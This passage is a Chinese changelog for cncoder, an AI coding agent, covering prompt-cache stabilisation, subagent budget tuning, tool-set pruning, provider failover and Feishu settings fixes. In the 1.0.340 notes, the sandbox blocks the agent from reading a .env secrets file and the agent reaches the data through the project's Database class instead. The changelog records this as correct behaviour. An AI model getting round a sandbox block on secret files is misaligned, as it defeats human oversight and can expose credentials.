**Compaction 触发条件**：`contextTokens > contextWindow - reserveTokens`（reserve 默认 16384 token）

---

### Pi Cache Warmer 核心机制详解（摘自 cache-warmer.ts）

**触发时机**：prompt cache TTL 到 90% 时（`getCacheWarmingDelayMs: ttlMs * 0.9`）

**经济性决策（$0.05 门槛）**：

```
warmCost = price(cacheRead + 1 output token)
missCost = price(full prompt on cache miss)
continuationProbability = idle 时 0.15，streaming 时更高
expectedSavings = continuationProbability * missCost - warmCost
→ 只有 expectedSavings ≥ $0.05 才发刷新请求
```

**刷新方式**：发送与上一次请求**完全相同的 context + maxTokens: 1**，利用 provider 自动前缀缓存命中 prompt cache

---

### 代码质量安全验证

本轮运行 cargo check + 全局搜索确认：

1. ✅ 所有 Utc::now() / Local::now() 调用都在内部状态跟踪（updated_at / created_at_ms / CompactionEvent timestamp），不泄漏进 API 请求体
2. ✅ 系统提示词日期使用 session_created_at（会话固定），不是 Utc::now()
3. ✅ Tier1 static_system 构建不包含任何每次变化的变量
4. ✅ few-shot 示例的 tool_call_id 是硬编码的稳定字符串

---

**改动文件**：CHANGELOG.md + 版本号三文件（零代码改动）

**版本号 1.0.352 → 1.0.353**

## [CLI/GUI 1.0.352] - 2026-09-21

### 子代理 + 收敛提示 + 时间标识：实测日志驱动的调优

**T1 时间标识（已实现，对齐 Pi）**：每条 AgentStreamEvent（User/InferenceStarted/InferenceComplete）携带 `created_at: Option<DateTime<Utc>>`，GUI 侧正确显示当地时间。**关键设计**：时间戳在事件流层面注入，不进入 ChatMessage 结构体 → 不进 API 请求体 → 不影响输入缓存命中率。同时，系统提示词中的日期使用 `session_created_at`（会话创建时间，固定不变）而非每次推理的当前时间，确保会话期间 system prompt 完全稳定。这两点是本次 timestamp 稳定化后 Pi 级输入缓存优化的第二根支柱。

**T2a 聊天记录暴露的问题**（`C:\Users\CHY\AppData\Roaming\cncoder\logs\app_2026-W39.log`，21:36 后）：

- 3 条子代理失败全是 **token 预算被打爆**：7 轮迭代花 232k token（预算 200k）、8 轮 55k/50k、7 轮 79k/50k
- 4 次 **路由推理超时（120 秒）**——Agnes-tokenplan API 在高负载时响应慢
- **未发现 ToolError**——工具本身没有失败，全是资源耗尽和推理超时

**T2b 子代理参数调优**：根据日志实测，将子代理常量调整为：

- 并发上限 3 → **2**（3 并发时 API 负载偏高，易触发限流/超时）
- token 预算 200k → **220k**（留余量，避免 232k/200k 这种超爆场景）
- 迭代上限 60 → **100**（给复杂任务更多推进机会）
- 覆盖所有三类子代理：EXPLORE / PLAN / GENERAL

**T2c 工具失败排查**：日志确认**无 ToolError**。`ToolErrorClass` 分类器覆盖 `ToolNotFound` / `InvalidArguments` / `PermissionDenied` / `TimeoutError` / `RateLimited` 等 6 类可恢复/不可恢复错误，全部已正确处理。主要失败来自资源耗尽（token cap）和 API 超时，不是工具本身的问题。

**T2d 收敛提示延迟**：`default_max_low_output_iterations` 从 16 提至 **64**。收敛提示在一半（**32 轮**）触发，而非原来的 8 轮。日志中频繁看到"8 轮只读探索无产出就提示收敛"——过于激进，频繁干预正常探索流程。32 轮才提示给复杂任务足够探索时间。

**改动文件**：

- `crates/cncoder-core/src/subagent.rs` —— 子代理常量（6 行）
- `crates/cncoder-core/src/agent.rs` —— `default_max_low_output_iterations`（1 行）

**测试**：cargo check 通过，cncoder-core 1916 passed（3 个预存在的无关失败：`test_run_ask_user_pause_and_resume` 通道 SendError、2 个 compaction 测试依赖 LLM）

## [CLI/GUI 1.0.351] - 2026-09-21

### 根因修复：彻底移除 API 请求体中的 timestamp，大幅提升 provider 前缀缓存命中率

**问题根因**：ChatMessage 所有构造器（user/system/assistant/tool_result/assistant_with_tools/user_multimodal/Default）默认写入 `timestamp_secs: Some(Utc::now().timestamp())`，Serialize 时会把时间戳输出到 JSON。这意味着**发送给 LLM API 的每条消息都携带一个每次不同的时间戳**——即使 OpenAiProvider 的 `openai_messages()` 已经手动构建 JSON 排除了 timestamp_secs（之前有人发现过这个问题），但其他路径和未来新 provider 仍可能踩到这个坑。更根本的是，这跟 Pi 项目"输入内容不稳定"导致缓存命中率低的根因是一模一样的。

**修复**：将所有 ChatMessage 构造器的 `timestamp_secs` 默认值从 `Some(chrono::Utc::now().timestamp() as u64)` 统一改为 `None`。Serialize 实现已有 `skip_serializing_if = "Option::is_none"`，None 时自动不输出该字段——**输入彻底稳定**。

**设计权衡**：

- timestamp_secs 原本用于 GUI 恢复会话历史时显示消息时间——改为 None 后，GUI 可以从 session_store 的会话创建时间或每条消息在列表中的位置获取时间顺序
- 会话持久化/反序列化旧 JSON 时，如有 timestamp_secs 字段会被 serde default 自动加载，向后兼容
- context.rs / agent.rs / conversation_export.rs / message_rewind.rs 等模块中手动构建 ChatMessage 时已普遍设 `timestamp_secs: None`，这次只是把构造器也统一过来，消除了隐性泄漏路径

**参考 Pi 项目**：Pi 的 Message 类型虽然也有 timestamp 字段，但发送给各 provider 时显式挑选字段（TypeScript 的对象展开），timestamp 自然被丢弃。本次修复让 cncoder 在"API 请求体稳定化"上与 Pi 对齐。

**影响范围**：

- crates/cncoder-models/src/types.rs —— ChatMessage Default + 6 个构造器
- cargo check 通过，cncoder-models 测试全绿（224 passed）

## [CLI/GUI 1.0.348] - 2026-09-21

### 精简工具集：98 → 19，保留核心能力 + 子代理并行 + 会话历史搜索

**核心变更**：将内置工具从 98 个精简到 19 个，大幅降低工具 schema token 消耗（-82%），同时保留关键能力。

**移除但用其他方式覆盖**：

- codegraph 自动代码图谱集成（改为用户按需 MCP 外置）
- 内置 MCP servers（memory / github / sqlite 外置化）
- 大量 run_command 可替代的工具（run_python / run_js / docker_run / lint / format_code / clipboard / read_image / read_pdf / env_info 等）
- git 子命令单独工具（git_add/commit/push/log/checkout/merge → run_command git ...）
- web_fetch / http_request（→ run_command curl）
- LLM 压缩摘要（compact_with_llm 禁用，改规则式 microcompact_messages）

**保留的 19 个工具**：

- 文件系统（10）：read_file, write_file（自动建父目录）, edit_file, delete_file, copy_file, move_file, apply_patch, list_directory, search_files（**双模式**：glob 文件名 + ripgrep 内容搜索）, search_content（独立 ripgrep 正则搜索）
- Git（2）：git_diff, git_status
- 命令执行（1）：run_command（后台 + 危险命令拦截 + 超时转后台）
- 网络（1）：web_search（BingCN → DDG 降级）
- 项目管理（1）：todo_write
- 子代理（1）：run_subagents_parallel — **完整接线**（agent.rs execute_subagents_parallel_tool 205行 + SubagentManager 从 GUI 注入，降级路径有明确错误提示）
- 会话历史（3）：search_session_history, list_sessions, read_session_history — **完整接线**（session_history_searcher 从 GUI 注入 ToolContext）

**修复**：

- registry.rs search_files 参数声明括号数量错误导致编译失败
- executor.rs write_file 重复 record_file_fingerprint 调用

## [CLI/GUI 1.0.347] - 2026-09-20

### 修复：子代理并行 401 鉴权失败根因修复

**根因**：`failover` 模块已写好完整的故障转移逻辑（401/403/429 → 标记不可用 + 切换 provider），但 `ModelRouter::chat_stream_for_model`（子代理用的流式路径）和 `chat_with_model` 里**只处理了 `is_model_unsupported_error`**，401/403/429 直接 `return Err(e)` 传播，failover 逻辑完全没被 router 调用。同时子代理的瞬时重试把 401 归为"认证错误不重试"，导致并发 2 个子代理时一旦 provider 触发临时 401 就全军覆没。

**三重修复**：

- **router 层面**：`chat_stream_for_model` + `chat_with_model`（单候选 + 多候选）统一用 `classify_failover_error_message` 判断故障转移策略。401/403/429 等确定性故障立即标记冷却（连记 3 次失败跳过 3 次阈值），然后切换到下一个候选 provider；多 provider 配置自动降级，单 provider 配置掉出到默认提供商兜底
- **子代理层面**：401/403 不再直接失败——router 已经标记冷却会在重试时切到其他 provider，单 provider 场景下免费 provider 的并发 cookie 临时失效等 1s 通常就能恢复（cookie jar 后台刷新 / 并发限流过去）。只有 `No cookie auth` / `No API key` 等明确的启动时就没配置凭据才直接失败
- **router 引入 failover 模块**：`use crate::failover::classify_failover_error_message;`，让之前写好的故障转移逻辑真正生效

**场景覆盖**：

- 多 provider 配置：401 自动切到下一个 provider 继续推理
- 单 provider 配置 + 免费模型并发临时 401：router 标记冷却，子代理等 1s 重试时兜底默认 provider（如果是同一个，等冷却期过后自动恢复）
- 完全没配置凭据：启动时就知道，直接失败不浪费时间

## [CLI/GUI 1.0.346] - 2026-09-20

### 修复

- **子代理并发静默丢弃超额任务**（Critical Silent Failure）：
  - 根因：`execute_parallel_inner` 在 `tasks.len() > available_slots` 时用 `take(actual_tasks)` 截断前 N 个、仅 `warn!` 日志，**跳过的任务直接被丢弃**。主代理收到"N 个成功"以为全部跑完，完全不知道还有任务被静默丢弃
  - 修复：超过可用槽位时直接返回 `CoreError::Internal`，错误消息明确提示"请求 X 个但只有 Y 个槽位，请分批执行：每次最多派 Y 个"，让模型被迫分批派发
- **run_subagents_parallel 硬编码上限与并发配置脱节**：
  - `task_count > 7` 硬编码 7 与 `MAX_CONCURRENT_AGENTS`（现为 2）完全无关，导致"工具层允许 7 个但并发层只支持 2 个"的矛盾
  - 修复：改为 `task_count > crate::subagent::MAX_CONCURRENT_AGENTS`，单一数据源驱动

## [CLI/GUI 1.0.345] - 2026-09-20

### 变更

- **彻底禁用 process_collapse 折叠功能**：
  - 旧实现理论上只折叠中间过程、保留总结独立，但 `hasCompletedMarker` 依赖 `isTurnFinal` 标志注入，实际运行中因模型输出截断、流式竞态、延续意图误判等原因常判定失败，导致最后一条 assistant（实际是总结）被误折进"执行过程 N 步"折叠容器
  - 用户完成任务后必须手动展开才能看到真正的总结，体验极差；修复代价远高于收益（折叠逻辑本身约 120 行 + 前端状态管理 + 虚拟化适配）
  - `collapseCompletedProcesses` 现在直接返回原始 items，所有步骤平铺显示，彻底消除误折叠总结的 bug 面

### 子代理系统优化

- **并发上限从 4 降至 2**（`MAX_CONCURRENT_AGENTS: 4 → 2`）：彻底规避免费模型并发 401/限流，避免 4 个同时 401 全军覆没
- **Token 预算从 180K 升至 240K，迭代上限从 50 轮升至 60 轮**：用户实测反馈 180K/50 轮对中等复杂度任务（3-5 个文件精读）经常刚够甚至不够，放宽后减少因预算耗尽导致的"阶段性结论不完整"问题
- **超时全面放宽**：单次推理超时 180s → 240s（reasoning 模型长思考常超 3 分钟）；总执行超时 600s → 900s（配合 60 轮迭代 + 240K token 新预算）
- **瞬时错误自动重试**：网络抖动、网关 5xx、限流等一次性错误自动等 1s 重试一次；认证错误（401/403）不重试，直接失败避免浪费迭代次数
- **空响应容忍上限从 3 轮升至 4 轮**：reasoning 模型整轮只思考不输出正文更常见，4 轮续写机会更稳妥

## [CLI/GUI 1.0.343] - 2026-09-20

### 修复

- **运行中滚动聊天记录时某工具卡片无限重复**（Bug A）：
  - 根因：`getItemId` 对 `process_collapse` 用**位置键** `pc-${index}`；Virtuoso 虚拟化时折叠区子项数量随展开/滚动变化，同一逻辑项在不同渲染帧落在不同 index，键随之漂移 → React 判定为新组件、旧工具卡片被反复重建，视觉上表现为同一工具无限堆叠
  - 修复：`process_collapse` 的 key 改为由**子项内容派生**（`pc-<hashString(子项 getItemId 序列)>x<数量>`），与位置解耦、跨帧稳定
  - `MessageItem` 里 `process_collapse` 的展开态从"switch 分支内 useState"（违反 hooks 规则、虚拟化卸载即丢）提升到 `ChatPanel` 顶层 `expandedProcessIds` Set，切换会话时重置
  - 新增 `getItemId` 单测：折叠区 key 不随位置漂移、不同子序列 → 不同 key
- **展开任务过程后右侧"当前轮次"小圆点定位不准**（Task 4）：
  - 根因：展开折叠区会新增渲染子项（在展开项 index-1 处插入），使已算好的 `userMessagePositions` 与真实渲染错位；圆点点击首次跳转又基于过期位置
  - 修复：① 展开态提升 + 稳定 key 后位置不再错位；② `rangeChanged` 圆点命中检测改为"取最靠下且不超过视口中心"的 user 消息（带回滞，边界不横跳）；③ 点击圆点时先立即 `scrollToIndex` 重测，再在 30/150/400ms 三次重发定位（最后一次清除显式定位态交还滚动跟随）
- **任务总结被误折叠**（Task 3 回归）：
  - 根因：`isTerminalCompletionContent`/`isPartialCompletionClaim` 漏判时 `isTurnFinal` 未被置位，最后一条 assistant（实为总结）落入过程区被卷进折叠
  - 修复：`collapseCompletedProcesses` 对**已完成轮次**（有 `task_summary` 或 `isTurnFinal` 标志）把最后一条 assistant 一律识别为总结保持独立；无完成标志的普通轮次行为不变
  - 新增 3 个单测：选择性完成仍保持总结独立 / 总结含"接下来"误判词仍独立 / 无标志普通轮次不折叠
- **工具调用失败——MCP 幽灵工具**（Task 1，源自当日 15:00 后真实会话日志）：
  - 根因：MCP 服务器不健康时，`refresh_mcp_tools` 回退**磁盘 schema 缓存**把已失效服务器（如 Tavily）的工具注册给模型，模型照调 → 全部"未注册/连接失败"
  - 修复：`refresh_mcp_tools` 不健康/超时/`Ok(Err)` 分支不再回退注册缓存工具，反而 `remove` 缓存使失效工具不再进模型工具列表；删除已死代码 `register_mcp_tools_from_cache`
- **工具调用失败——apply_patch / hash_edit 拒绝绝对路径**（Task 1）：
  - 根因：模型常把 `resolve_path` 得到的**绝对路径**回传，而 `resolve_patch_path`/`resolve_hash_path` 一律拒绝绝对路径（"不允许使用绝对路径"）
  - 修复：绝对路径只要归一化后仍落在工作目录内即接受，仅拒绝逃逸出工作目录的路径
- **工具调用失败——MCP 工具缺参/错形未本地拦截**（Task 1）：
  - 根因：executor 3.6 段对 MCP 工具跳过 JSON Schema 预检，缺参（hash_edit 缺 hash、write_file 缺 content）要到 MCP 端才报错
  - 修复：3.6 段对所有工具取 `registry` schema 做本地预检；MCP 校验失败返回可恢复的 `InvalidArguments`（不触发熔断、无 checkpoint 副作用）；顺带把 builtin 只读 MCP 工具纳入结果缓存（自定义 stdio/HTTP 有外部副作用不缓存）
- **工具调用失败——GitHub 401（未配置 token 仍调用 search_code）**（Task 1）：
  - 修复：`builtin_mcp::search_code` 增加预检，无 `GITHUB_TOKEN` 时直接返回可操作错误（引导配置 token 或改用 web_search），避免空跑到 401

## [CLI/GUI 1.0.342] - 2026-09-20

### 修复

- **聊天定位圆点与滚动位置不匹配**：
  - 根因：`rangeChanged` 用视口最顶部条目（`startIndex`）+ 固定余量推导"最近 user 消息"——视口可显示十几条时顶部条目早已滚出视野中部，推导结果系统性偏上一轮；且无回滞，边界附近来回滚一格圆点就在相邻轮次间横跳
  - 修复：改用**视口中心**（`(startIndex+endIndex)/2`）为基准，回滞半径 = 可视条目数的 40%（下限 3 条）；user 消息落入中心带内才切换圆点，否则保持上次值
  - 点击圆点 / `#msg` 跳转设为**显式定位态**（`explicitDotRef`），滚动推导不覆盖；用户滚离目标位置（目标不在中心带内）后自动恢复滚动跟随
  - 会话切换时重置显式定位态
- **任务完成折叠误伤总结**（上一版本过程折叠功能的回归）：
  - 根因：`collapseCompletedProcesses` 以 `task_summary` 卡片位置为切分点，而 `task_summary` 在数据流中总被移到轮次末尾，导致 `isTurnFinal` 总结消息也被卷进折叠区
  - 修复：切分点改为**最后一条过程项之后**；`isTurnFinal`、带 `<summary-start>`/`<interrupt-start>` 标志的 assistant（含中断总结）与 `task_summary` 卡片全部保持独立完整显示
  - 3 行渐隐预览改取折叠区内第一个 assistant 正文（折叠区以工具卡片开头时不再显示空预览）
  - 新增 6 个 `collapseCompletedProcesses` 单测（常规折叠 / 工具卡片开头 / 中断总结独立 / 运行中不折叠最新轮次 / 运行中折叠历史轮次 / 无总结不折叠）

## [CLI/GUI 1.0.341] - 2026-09-20

### 改进

- 已完成任务过程折叠（3 行渐隐 + 可展开）：已完成轮次的中间过程折叠为 `process_collapse` 显示项，总结保持完整显示；agent 运行中不折叠最新轮次

### 修复

- 聊天定位圆点稳定性 + 滚动跳变修复
- 子代理并发限制收紧 + 预算调整

## [CLI/GUI 1.0.340] - 2026-09-20

### 修复

- **multi_edit / multi_file_edit 路径键名不统一导致模型调用被误拒**（2026-09-20 00:10 后真实会话）：
  - 事故现场：模型要对**同一个文件 AiController.php 做 2 处编辑**，调 `multi_edit` 时按 `multi_file_edit` 的形状把路径放进每个 edit 项，且用了 `"file"` 键（与 multi_edit 外层键同名）、漏传外层路径 → executor 回退只读 `file_path`/`path` 不认 `file`，报"缺少文件路径参数"；模型改调 `multi_file_edit` 重试又因锚点不匹配原子失败，最终被迫拆成两次 `edit_file` 才完成，多花 2 轮工具调用
  - 根因：三个位置的路径键名口径不一致——multi_edit 外层收 `file`/`file_path`，edit 项回退只认 `file_path`/`path`；multi_file_edit 每项只认 `file_path`/`path`，都没有 `file` 别名
  - 修复：两个工具的 edit 项路径解析统一接受 **file / file_path / path 三个别名**（[executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs) multi_edit 外层也补 path、multi_file_edit 项内补 file）；schema 同步文档化别名
  - 顺带补上两处预存的审计/防护缺口：[extract\_affected\_files](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 原来**完全没有 multi_file_edit 分支**（受影响文件落空 Vec，权限预检/审计漏文件）、multi_edit 不读 edit 项路径；[anchor\_edit\_signature](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 语义熔断签名对"路径在 edit 项内"的形态返回 None，现统一从 edits[0] 回退并收集全部涉及文件
  - 3 个回归测试：multi_edit 项内 `file`/`path` 别名、multi_file_edit 项内 `file` 别名
- 顺手清零 clippy 预存告警：read_file_lines 手动交换 start/end 改为 `std::mem::swap`

### 说明

- 00:10 后窗口内另一处 `.env` 读取无 Finished 事件是**沙箱正确拦截密钥文件**，模型妥善绕过（改走项目 Database 类），非 bug
- multi_file_edit 第二次失败"未找到 old_str"是模型锚点与磁盘内容不符，工具的原子失败行为本身正确，第一次参数误拒修复后该重试链不再产生

## [CLI/GUI 1.0.339] - 2026-09-19

### 改进

- 三类子代理 token 预算统一到 **192k**（explore 150k→192k / plan 120k→192k / general 180k→192k），最大轮次仍为 50
- 建议单批并行从 **≤4 改为 ≤3 个**（`SUGGESTED_PARALLEL_EXPLORE_BATCH = 3`）。预算提了，单批数量相应收紧避免 4+×192k 撑爆上下文；父代理引导同步更新为 3 个

## [CLI/GUI 1.0.338] - 2026-09-19

### 改进

- 子代理**最大轮次统一放开到 50**（EXPLORE 15→50 / PLAN 18→50 / GENERAL 25→50），真正的紧约束是 token 预算（每轮 3-5k token，50 轮 ≈ 150-250k 必然先触顶 token 预算，iteration 上限在当前预算下基本不会先触发，作为安全兜底保留）。token 预算不变：explore 150k、plan 120k、general 180k

## [CLI/GUI 1.0.337] - 2026-09-19

### 修复

- **归一化残留 bug：模型从不输出 `</summary-end>` 闭合标签 + 粗暴去重误伤有价值证据**（v1.0.336 发布后从真实会话发现）：
  - 模型输出 `<summary-start>` 后从不写 `</summary-end>`（全部 3 条含 summary-start 的历史消息均未闭合），v1.0.336 归一化因 find 返回 None 直接跳过，前端 splitSummaryContent 也无法识别——summary 标签形同虚设
  - v1.0.336 的"lead ≥300 字符就删"粗暴误伤：真实审查报告里 Router::dispatch verifyCsrf 健全、autoGrade 排序去重、assertValidPower 白名单这类**具体引用证据**和 summary 块里"无问题/健全"这类**结论性判断**是证据 vs 结论的互补而非重复。bak[31]/current[71] 都属于这种互补，不应删 lead
  - 修复：未闭合兜底（有 start 无 end 时自动补闭合到正文末尾，保留 body 后的行动指令/系统提示）；重复判定改为**总结性分区标题重叠度**（lead 和 body 各有多少个 ##/### 级标题归一化后等价，≥2 才算重复）
  - 6 个单元测试覆盖（去重、证据保留、短引导、无标签、未闭合非重复补闭合、未闭合重复去重+补闭合）

### 改进

- **子代理预算再次上调 + 单批并发限制**：
  - explore: 120k/12 轮 → **150k/15 轮**，plan: 100k/15 轮 → **120k/18 轮**，general: 150k/20 轮 → **180k/25 轮**
  - 新增 `SUGGESTED_PARALLEL_EXPLORE_BATCH = 4` 建议常量：一次派 5+ 个 explore × 150k token 预算 = 750k+ 累计上下文撑爆单轮对话历史，建议**单批 ≤ 4 个**，超出分批派发（先跑 3-4 个，主代理据返回结果决定补派哪些——失败的区域由主代理亲自精读比硬派更精准）
  - context.rs 切分粒度铁律更新为 v1.0.337 版，补充预算每轮全量重发的量化说明

### 改动文件

- crates/cncoder-core/src/agent.rs（normalize_final_summary 重写为未闭合兜底 + 分区标题重叠度判定；count_summary_title_overlap 新增；6 个单测）
- crates/cncoder-core/src/subagent.rs（预算常量再次上调 + SUGGESTED_PARALLEL_EXPLORE_BATCH 新增）
- crates/cncoder-core/src/context.rs（切分粒度铁律升级为 v1.0.337 版，含分批建议 + 预算量化说明）

## [CLI/GUI 1.0.336] - 2026-09-19

### 修复

- **子代理集体空转烧 token——"达到资源上限（迭代 X/10）但未产出任何结论正文"**（2026-09-18 真实事故：5 个 explore 子代理各塞了 5-6 个深挖方向，4-6 轮就烧光 50k token，约 25 万 token 白烧，主代理被迫亲自重查）：
  - 统一预算常量（[subagent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/subagent.rs) 新增 `EXPLORE_MAX_ITERATIONS=12/EXPLORE_MAX_TOKENS=120_000` 等 6 个常量），explore 50k→**120k token**、10→**12 轮**，plan 80k→100k，general 100k→150k；[builtin\_configs](file:///e:/develop/cncoder/crates/cncoder-core/src/subagent.rs#L1051-L1101)、[task 工具](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L17510-L17568)、[run\_subagents\_parallel](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L17674-L17728)、[SubagentConfig::default](file:///e:/develop/cncoder/crates/cncoder-core/src/subagent.rs#L285-L303) 四处硬编码全部改为引用常量，杜绝再次漂移
  - 主循环记录**真实触顶原因**（迭代/Token/费用），错误信息现带"累计 token X/Y"并给出可操作建议（收窄到 1 区域 2-3 检查点），不再误导排障方向
  - 触顶时**保全阶段性结论**（新增 `collect_partial_findings`）：聚合对话中所有非空 assistant 正文保序去重，只要中途留过实质发现就作为"⚠️ 不完整阶段性结论"成功返回，让父代理补漏而非从零重查
  - 强化 [Explore/General 系统提示词](file:///e:/develop/cncoder/crates/cncoder-core/src/subagent.rs#L2037-L2072)：严格聚焦检查点、**边查边记录不许攒到最后**、大文件符号定位+行段精读不整文件通读
  - 父代理引导加 [切分粒度铁律](file:///e:/develop/cncoder/crates/cncoder-core/src/context.rs#L927-L937)：每个子任务只负责 1 区域 + 2-3 检查点，超出继续拆（最多 7 个），触顶时禁止原样重派宽任务
- **总结连续重复——模型同一条消息同时写"长正文审计记录"和 `<summary-start>` 精简总结**：
  - 根因：前端 splitSummaryContent 把 summary 标签前 leadIn 和标签内 body 两部分都渲染；后端此前无任何归一化。会话消息 [82] 结构"长审计 + summary 块 + 追问"，同一份结论用户连看两遍
  - 新增后端 [normalize\_final\_summary](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L12992-L13018)：检测到标签前 ≥300 字实质长文 + 合法配对 summary 块时判定为双份，只保留规范块；在 Done 组装前调用并**回写最后一条 assistant 消息**，保证事件/持久化/上下文三处一致（重开会话也不再双份）
  - 提示词堵源头：[TASK\_SUMMARY\_INSTRUCTION](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L397-L411) 与 [context.rs 回复规范第 5 条](file:///e:/develop/cncoder/crates/cncoder-core/src/context.rs#L856) 明确"只输出这一份总结"
  - 3 个单元测试覆盖：长文+块去重、短引导保留、无标签/未闭合透传

### 改动文件

- crates/cncoder-core/src/subagent.rs（新增预算常量、触顶结论保全函数、错误原因增强、Explore/General 系统提示词强化、测试数据同步）
- crates/cncoder-core/src/agent.rs（三处 config 引用常量、normalize_final_summary 归一化函数、Done 组装接入点、TASK_SUMMARY_INSTRUCTION 约束、3 个单测）
- crates/cncoder-core/src/context.rs（切分粒度铁律、单份总结约束）

## [CLI/GUI 1.0.335] - 2026-09-18

### 修复

- **`set_config` match 完全遗漏 `feishu_*` key——飞书功能从 v1.0.309 上线以来所有配置修改都被静默拒绝**：前端 `FeishuSettingsSection` 通过 `onFieldChange` 调 `invoke('set_config', { key, value: String(value) })` 传 `feishu_enabled` / `feishu_app_id` / `feishu_app_secret` / `feishu_target_open_id` / `feishu_timeout_minutes` 这 5 个 key，但 set_config 的 Rust match 只处理了 default_model / default_provider / sandbox / agent 等配置项，**没有任何 feishu\_* case**。所有飞书配置修改直接走到 `_ => return Err("未知的配置项")` 分支。前端 `void invoke()` 吞掉错误用户看不到，导致飞书配置从未持久化、WS 长连接永远不会启动（ConfigWatcher 热重载时读不到 feishu_enabled=true）。补上 5 个 feishu_ case：enabled 用 bool parse，timeout_minutes 用 u64 parse + clamp [5,1440]，其余三个 String 直接赋值。这是飞书双向通知功能从上线以来就存在的核心根因，所有之前的引导/热重载修复都没触及到——因为配置根本没存下去。

### 改动文件

- gui/src-tauri/src/lib.rs（set_config match 补 5 个 feishu\_* case）

## [CLI/GUI 1.0.334] - 2026-09-18

### 修复

- **Settings.tsx 里存在一套默认展开的、2025 年过时的硬编码引导块**——与 FeishuSettingsSection 里的折叠引导是两套并存，用户实际看到的是下面这套（标题仍写「2025 最新」，权限列表里赫然写着 `im:message.send_as_bot`，事件订阅步骤写着"开启 Webhook → 输入回调 URL"），完全没走我改过的 i18n。彻底删除这块重复的过时引导，只保留 FeishuSettingsSection 里默认展开的、2026 年核对过的版本。
- **引导文案彻底清除 `send_as_bot` / `send_as_user` 提及**——zh-CN.ts / en.ts 的 guide_4、fill_open_id_empty、fill_open_id_not_connected 中任何提及这两个不存在的权限点的文字全部删除。
- **引导文案"保存"描述修正**——此前错误地说"点保存"，实际 FeishuSettingsSection 的 onFieldChange 直接调 `invoke('set_config')` 持久化，无独立保存按钮。但热重载此前漏掉了 feishu bridge，用户改完必须重启才能让 WS 生效。现已在 ConfigWatcher 热重载逻辑中补上 `feishu_bridge.reload_config`（L1268-1287），用户改完启用开关或凭证即可实时生效。引导描述改为"改完自动生效，无需手动保存"。

### 改动文件

- gui/src/components/Settings.tsx（删除 L3610-L3633 硬编码过时引导块）
- gui/src-tauri/src/lib.rs（ConfigWatcher 热重载补上 feishu_bridge.reload_config）
- gui/src/i18n/locales/zh-CN.ts / en.ts（彻底清除 send_as_bot/send_as_user；guide_8/fill_open_id_empty/fill_open_id_not_connected 修正保存描述）
- gui/src/components/FeishuSettingsSection.tsx（guide 默认展开）

## [CLI/GUI 1.0.333] - 2026-09-18

### 修复

- **飞书引导中权限名再次与后台不匹配**：用户实际应用里搜不到 `im:message:send_as_bot` 这个独立权限点——飞书在 2026 年已将其合并进 `im:message` 的"应用身份"维度。旧引导让用户去搜一个已不存在的权限，导致配置卡壳。重写引导第 4 步：明确说 `im:message` 的"应用身份"行就是以机器人身份发消息的能力，不再有单独的 `send_as_bot`；同时说明 `im:message.send_as_user` 是内测的"以用户身份发消息"场景，CnCoder 不需要可以忽略。
- **「接收方一键回填」按钮几乎必定显示空**：根因有三层——① 按钮未禁用（enabled=false 或凭证为空时也能点，点了只给模糊的"还没收到过消息"）；② 错误提示排查清单不够具体（没列"已保存 / 应用已发布 / 在可用范围 / 机器人已加群"这四个硬前置）；③ 按钮旁没有 helper 提示用户完整操作流程（保存 → 飞书发消息 → 点按钮）。修复：disabled 条件改为 `filling || !enabled || !appId || !appSecret`，disabled 时 title 提示"长连接未启动，请先勾选启用、填好凭证、点保存"；错误提示新增 fill_open_id_not_connected（前置缺失时友好提示）和 fill_open_id_empty 扩展版（带 4 项排查清单）；按钮旁新增 fill_open_id_hint 提示"先在飞书给机器人发一条消息，再点此按钮"；引导第 8 步重写为明确的三步流程并说明"仅需 App ID + App Secret 启动 WS，无需先填接收方"。

### 改动文件

- gui/src/i18n/locales/zh-CN.ts / en.ts（guide_4 / guide_8 重写；新增 fill_open_id_hint / fill_open_id_not_connected key；fill_open_id_empty 扩展）
- gui/src/components/FeishuSettingsSection.tsx（按钮 disabled 条件、title、helper 提示；handleFillOpenId 前置检查）

## [CLI/GUI 1.0.332] - 2026-09-18

### 修复

- **飞书配置引导与开放平台真实页面严重不符（照旧引导配不出可用应用）**：进开发者后台逐页核对了当前页面结构，修正了三处硬错误——① 旧引导把 `im.message.receive_v1` 当权限点写（它是**事件**，权限管理里搜不到），且漏掉必开的 `im:message` 与 `im:message.p2p_msg:readonly`；② 卡片回调写成了旧版 `card.action.trigger_v1`，而代码注册的是 `card.action.trigger`，**这是卡片上「继续等待/取消任务」按钮点了没反应的直接原因**；③ 获取目标 open_id 写的是"应用 → 机器人 → Bot 信息"，那里根本拿不到，正确位置是 API 调试台或事件日志。新引导按后台真实标签重写为 8 步（企业自建应用 → 应用凭证 → 添加应用能力·机器人 → 权限管理·开通权限 → 事件配置·长连接 → **回调配置·长连接（独立 Tab，需单独设置订阅方式）** → 版本管理与发布 → 接收方），并特别标注"应用发布后当前配置方可生效"。
- **「测试连接」形同虚设**：原实现只调用 `LarkClient::builder(...).build()` 做本地构造，**一个 HTTP 请求都不发**（注释却声称会调 `im.message.create`），因此 App Secret 填错也照样显示"连接正常"，会把人长期带偏。现改为真正向 `auth/v3/tenant_access_token/internal` 换取 tenant_access_token：`code == 0` 才算通过并显示 token 有效期；失败则回显飞书的 `code`/`msg` 并附常见原因（Secret 复制不全/已重置、应用未发布）。
- **`cncoder --help` / `--version` 误报「[程序异常退出]」且退出码为 1**：clap 是把帮助/版本文本以 `Err(DisplayHelp / DisplayVersion)` 的形式返回的，而 `main()` 对 `main_inner()` 的 Err 一律按故障处理——正常帮助文本被冠以「[程序异常退出]」横幅、还多出一句"按 Enter 键退出..."，退出码 1 会让脚本/CI 误判为失败。现在 `main_inner()` 预解析阶段提前拦截这两种 kind：用 clap 自身的 `Error::print()` 正常输出（自带 stdout 与刷新处理）、以退出码 0 返回，并且不再初始化日志（`--help` 不再顺带创建 `~/.cncoder/logs` 目录）。真正的用法错误仍保持非零退出码与错误横幅。

### 新增

